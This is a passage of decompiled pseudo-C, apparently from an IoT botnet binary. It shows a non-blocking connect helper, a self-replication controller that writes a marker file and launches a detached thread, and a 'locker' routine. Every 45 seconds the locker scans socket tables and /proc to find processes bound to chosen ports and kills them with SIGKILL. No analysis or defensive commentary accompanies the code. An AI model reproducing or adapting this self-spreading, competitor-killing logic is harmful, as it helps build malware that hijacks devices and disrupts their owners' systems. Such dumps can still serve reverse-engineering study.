    pFVar4 = fopen64((char *)(DAT_00016158 + 0x160d6),(char *)(DAT_00016154 + 0x160d4));
    if (pFVar4 != (FILE *)0x0) {
      fclose(pFVar4);
    }
  }
  if (**(int **)(DAT_0001615c + 0x160e6 + DAT_00016110) != local_1c) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return uVar6;
}


// ---------------------------------------------------------
// Function: nb_connect.constprop.0 @ 00016264
// ---------------------------------------------------------

uint nb_connect_constprop_0(uint param_1,uint param_2)

{
  uint __fd;
  uint uVar1;
  int iVar2;
  int *piVar3;
  int local_c8 [2];
  undefined8 local_c0;
  undefined8 local_b8;
  sockaddr local_ac;
  uint auStack_9c [32];
  int local_1c;
  
  local_1c = **(int **)(DAT_00016380 + 0x16272 + DAT_00016384);
  __fd = socket(2,1,0);
  if (-1 < (int)__fd) {
    uVar1 = fcntl64(__fd,3,0);
    fcntl64(__fd,4,uVar1 | 0x800);
    local_ac.sa_data._0_2_ = (ushort)((param_2 & 0xff) << 8) | (ushort)(param_2 >> 8) & 0xff;
    local_ac.sa_data[6] = '\0';
    local_ac.sa_data[7] = '\0';
    local_ac.sa_data[8] = '\0';
    local_ac.sa_data[9] = '\0';
    local_ac.sa_data[10] = '\0';
    local_ac.sa_data[0xb] = '\0';
    local_ac.sa_data[0xc] = '\0';
    local_ac.sa_data[0xd] = '\0';
    local_ac.sa_family = 2;
    local_ac.sa_data._2_4_ =
         param_1 << 0x18 | (param_1 >> 8 & 0xff) << 0x10 | (param_1 >> 0x10 & 0xff) << 8 |
         param_1 >> 0x18;
    iVar2 = connect(__fd,&local_ac,0x10);
    if (iVar2 == 0) {
LAB_00016338:
      fcntl64(__fd,4,uVar1);
      goto LAB_00016342;
    }
    piVar3 = __errno_location();
    if (*piVar3 == 0x73) {
      memset(auStack_9c,0,0x80);
      iVar2 = __fdelt_chk(__fd);
      local_c0 = DAT_00016370;
      auStack_9c[iVar2] = 1 << (__fd & 0x1f) | auStack_9c[iVar2];
      local_b8 = DAT_00016378;
      iVar2 = __select64(__fd + 1,0,auStack_9c,0,&local_c0);
      if (0 < iVar2) {
        local_c8[0] = 0;
        local_c8[1] = 4;
        iVar2 = getsockopt(__fd,1,4,local_c8,(socklen_t *)(local_c8 + 1));
        if (iVar2 == 0 && local_c8[0] == 0) goto LAB_00016338;
      }
    }
    close(__fd);
  }
  __fd = 0xffffffff;
LAB_00016342:
  if (**(int **)(DAT_00016388 + 0x1634a + DAT_00016384) == local_1c) {
    return __fd;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: qv3_selfrep_stop @ 000168f8
// ---------------------------------------------------------

void qv3_selfrep_stop(void)

{
  char *__name;
  
  __name = (char *)(DAT_0001691c + 0x16906);
  *(undefined4 *)(DAT_00016918 + 0x16908) = 1;
  unlink(__name);
  unlink((char *)(DAT_00016920 + 0x16914));
  return;
}


// ---------------------------------------------------------
// Function: qv3_selfrep_active @ 00016924
// ---------------------------------------------------------

undefined4 qv3_selfrep_active(void)

{
  return *(undefined4 *)(DAT_0001692c + 0x1692a);
}


// ---------------------------------------------------------
// Function: qv3_selfrep_run @ 00016930
// ---------------------------------------------------------

void qv3_selfrep_run(void)

{
  char *__file;
  int iVar1;
  pthread_t local_18;
  int local_14;
  
  iVar1 = DAT_000169bc;
  local_14 = **(int **)(DAT_000169b4 + 0x16938 + DAT_000169b8);
  if (*(int *)(DAT_000169bc + 0x16942) == 0) {
    __file = (char *)(DAT_000169c4 + 0x16974);
    *(int *)(DAT_000169bc + 0x16942) = 1;
    *(undefined4 *)(iVar1 + 0x16946) = 0;
    iVar1 = open64(__file,0x241,0x1a4);
    if (-1 < iVar1) {
      write(iVar1,(void *)(DAT_000169c8 + 0x16986),1);
      close(iVar1);
    }
    iVar1 = pthread_create(&local_18,(pthread_attr_t *)0x0,
                           (__start_routine *)(DAT_000169cc + 0x1699a),(void *)0x0);
    if (iVar1 == 0) {
      pthread_detach(local_18);
    }
    else {
      *(undefined4 *)(DAT_000169d0 + 0x169a6) = 0;
    }
  }
  if (**(int **)(DAT_000169c0 + 0x16954 + DAT_000169b8) == local_14) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: qv3_locker_once @ 000169d4
// ---------------------------------------------------------

int qv3_locker_once(void)

{
  int iVar1;
  undefined4 uVar2;
  FILE *__stream;
  uint uVar3;
  char *pcVar4;
  int iVar5;
  DIR *__dirp;
  dirent64 *pdVar6;
  ushort **ppuVar7;
  DIR *__dirp_00;
  ssize_t sVar8;
  int iVar9;
  ushort *puVar10;
  uint uVar11;
  int iVar12;
  uint uVar13;
  int iVar14;
  bool bVar15;
  uint local_674;
  uint local_668;
  uint local_664;
  undefined4 local_660;
  char acStack_65c [48];
  char acStack_62c [256];
  char acStack_52c [256];
  char acStack_42c [512];
  char acStack_22c [512];
  int local_2c;
  
  local_2c = **(int **)(DAT_00016bf0 + 0x169dc + DAT_00016bf4);
  __stream = fopen64((char *)(DAT_00016bfc + 0x169ee),(char *)(DAT_00016bf8 + 0x169ec));
  if (__stream == (FILE *)0x0) {
    iVar12 = 0;
  }
  else {
    uVar3 = getpid();
    iVar14 = DAT_00016c00 + 0x16a1a;
    fgets(acStack_62c,0x100,__stream);
    iVar12 = 0;
    iVar9 = DAT_00016c04 + 0x16a26;
LAB_00016a26:
    pcVar4 = fgets(acStack_62c,0x100,__stream);
    if (pcVar4 != (char *)0x0) {
      while( true ) {
        local_660 = 0;
        local_668 = 0;
        local_664 = 0;
        iVar5 = __isoc99_sscanf(acStack_62c,DAT_00016c08 + 0x16a4c,&local_668,&local_664,&local_660)
        ;
        uVar2 = local_660;
        if (iVar5 < 3) break;
        puVar10 = (ushort *)(DAT_00016c0c + 0x16a68);
        while( true ) {
          puVar10 = puVar10 + 1;
          if ((*puVar10 == local_668) || (*puVar10 == local_664)) break;
          if (puVar10 == (ushort *)(DAT_00016c0c + 0x16a7c)) goto LAB_00016a26;
        }
        __dirp = opendir((char *)(DAT_00016c10 + 0x16a86));
        if (__dirp == (DIR *)0x0) break;
        uVar13 = 1;
        iVar5 = DAT_00016c14 + 0x16aa0;
        local_674 = 0xffffffff;
LAB_00016aa6:
        pdVar6 = readdir64(__dirp);
        uVar11 = uVar13;
        if (pdVar6 == (dirent64 *)0x0) {
          uVar11 = 0;
        }
        if (uVar11 != 0) {
          uVar11 = (uint)(byte)pdVar6->d_name[0];
          if (uVar11 != 0) {
            ppuVar7 = __ctype_b_loc();
            pcVar4 = pdVar6->d_name;
            do {
              if (-1 < (int)((uint)(*ppuVar7)[uVar11] << 0x14)) goto LAB_00016aa6;
              pcVar4 = pcVar4 + 1;
              uVar11 = (uint)(byte)*pcVar4;
            } while (uVar11 != 0);
            uVar11 = strtol(pdVar6->d_name,(char **)0x0,10);
            bVar15 = SBORROW4(uVar3,uVar11);
            iVar1 = uVar3 - uVar11;
            if (uVar3 != uVar11) {
              bVar15 = SBORROW4(uVar11,1);
              iVar1 = uVar11 - 1;
            }
            if ((uVar3 != uVar11 && uVar11 != 1) && iVar1 < 0 == bVar15) {
              __snprintf_chk(acStack_52c,0x100,2,0x100,iVar5,uVar11);
              __dirp_00 = opendir(acStack_52c);
              if (__dirp_00 != (DIR *)0x0) {
                do {
                  do {
                    pdVar6 = readdir64(__dirp_00);
                    if (pdVar6 == (dirent64 *)0x0) goto LAB_00016b80;
                    pcVar4 = pdVar6->d_name;
                    __snprintf_chk(acStack_42c,0x200,2,0x200,iVar14,acStack_52c,pcVar4);
                    sVar8 = readlink(acStack_42c,acStack_22c,0x1ff);
                  } while (sVar8 < 1);
                  acStack_22c[sVar8] = '\0';
                  __snprintf_chk(acStack_65c,0x30,2,0x30,iVar9,uVar2,pcVar4);
                  pcVar4 = strstr(acStack_22c,acStack_65c);
                } while (pcVar4 == (char *)0x0);
                uVar13 = uVar11 >> 0x1f;
                local_674 = uVar11;
LAB_00016b80:
                closedir(__dirp_00);
              }
            }
          }
          goto LAB_00016aa6;
        }
        closedir(__dirp);
        bVar15 = uVar3 == local_674;
        uVar13 = uVar3 - local_674;
        if (!bVar15) {
          uVar13 = local_674;
        }
        if ((bVar15 || local_674 == 0) || (int)uVar13 < 0 != (bVar15 && SBORROW4(uVar3,local_674)))
        break;
        kill(local_674,9);
        iVar12 = iVar12 + 1;
        pcVar4 = fgets(acStack_62c,0x100,__stream);
        if (pcVar4 == (char *)0x0) goto LAB_00016bc2;
      }
      goto LAB_00016a26;
    }
LAB_00016bc2:
    fclose(__stream);
  }
  if (**(int **)(DAT_00016c18 + 0x16bd0 + DAT_00016bf4) == local_2c) {
    return iVar12;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: qv3_locker_thread @ 00016c1c
// ---------------------------------------------------------

void qv3_locker_thread(void)

{
  do {
    qv3_locker_once();
    sleep_ms(45000);
  } while( true );
}


// ---------------------------------------------------------
// Function: qv3_locker_run @ 00016c2c
// ---------------------------------------------------------

void qv3_locker_run(void)

{
  int iVar1;
  pthread_t local_10;
  int local_c;
  
  local_c = **(int **)(DAT_00016c80 + 0x16c3e + DAT_00016c84);
  iVar1 = pthread_create(&local_10,(pthread_attr_t *)0x0,(__start_routine *)(DAT_00016c88 + 0x16c46)
                         ,(void *)0x0);
  if (iVar1 == 0) {
    pthread_detach(local_10);
  }
  if (**(int **)(DAT_00016c8c + 0x16c68 + DAT_00016c84) == local_c) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
